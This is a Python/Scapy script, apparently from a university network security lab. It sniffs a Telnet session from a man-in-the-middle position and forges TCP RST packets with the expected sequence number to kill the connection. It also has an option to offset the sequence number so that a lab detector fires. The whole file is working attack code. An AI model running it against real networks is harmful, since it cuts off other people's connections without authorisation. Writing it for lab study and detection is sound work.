#!/usr/bin/env python3
"""Ataque TCP RST (TP2, Task 2) para a topologia do TP4.

Já em MITM (ver arp_spoof.py), fareja a sessão Telnet e forja um RST para a
derrubar, usando o seq seguinte esperado para o recetor o aceitar.

--direcao escolhe que sentido forjar; só cliente->servidor atravessa a firewall.
--desfasar N soma N ao seq forjado: com N>0 o RST fica propositadamente desfasado
("atacante ingénuo") e o detetor dispara de forma fiável; com N=0 (default) o
comportamento é o normal.

Uso (dentro do container atacante, com o arp_spoof.py a correr noutro terminal):
    python3 /ataques/rst_attack.py --iface eth0 --port 23
"""

from scapy.all import IP, TCP, sniff, send
import argparse


def fazer_spoof_rst(pkt, direcao, porta, desfasar):
    if TCP not in pkt or IP not in pkt:
        return

    ip_layer = pkt[IP]
    tcp_layer = pkt[TCP]

    # Ignorar os nossos próprios RST (evita ciclo de RSTs).
    if tcp_layer.flags & 0x04:
        return

    # Em "para-servidor" só forjamos o sentido cliente->servidor (o que cruza a firewall).
    if direcao == "para-servidor" and int(tcp_layer.dport) != porta:
        return

    # Números de sequência que o segmento consome (dados + SYN + FIN).
    seglen = len(tcp_layer.payload)
    if tcp_layer.flags & 0x02:
        seglen += 1
    if tcp_layer.flags & 0x01:
        seglen += 1

    newseq = tcp_layer.seq + seglen + desfasar

    ip = IP(src=ip_layer.src, dst=ip_layer.dst)
    rst = TCP(sport=tcp_layer.sport, dport=tcp_layer.dport, flags="R", seq=newseq)

    send(ip / rst, verbose=0)
    print("RST forjado: {}:{} -> {}:{}  seq={}".format(
        ip.src, rst.sport, ip.dst, rst.dport, newseq))


def main():
    ap = argparse.ArgumentParser(description="Ataque TCP RST (TP2 Task 2)")
    ap.add_argument("--iface", default="eth0", help="interface de rede")
    ap.add_argument("--port", type=int, default=23, help="porta da sessão (Telnet=23)")
    ap.add_argument("--direcao", choices=("ambas", "para-servidor"), default="ambas",
                    help="que sentido forjar (para-servidor = só o que cruza a firewall)")
    ap.add_argument("--desfasar", type=int, default=0,
                    help="soma N ao seq forjado; N>0 = RST desfasado (detetor dispara)")
    ap.add_argument("--count", type=int, default=0,
                    help="quantos pacotes forjar antes de parar (0 = contínuo)")
    args = ap.parse_args()

    print("A farejar {} (tcp port {}) à espera da sessão...".format(args.iface, args.port))
    sniff(iface=args.iface,
          filter="tcp port {}".format(args.port),
          prn=lambda p: fazer_spoof_rst(p, args.direcao, args.port, args.desfasar),
          store=0,
          count=args.count if args.count > 0 else 0)


if __name__ == "__main__":
    main()
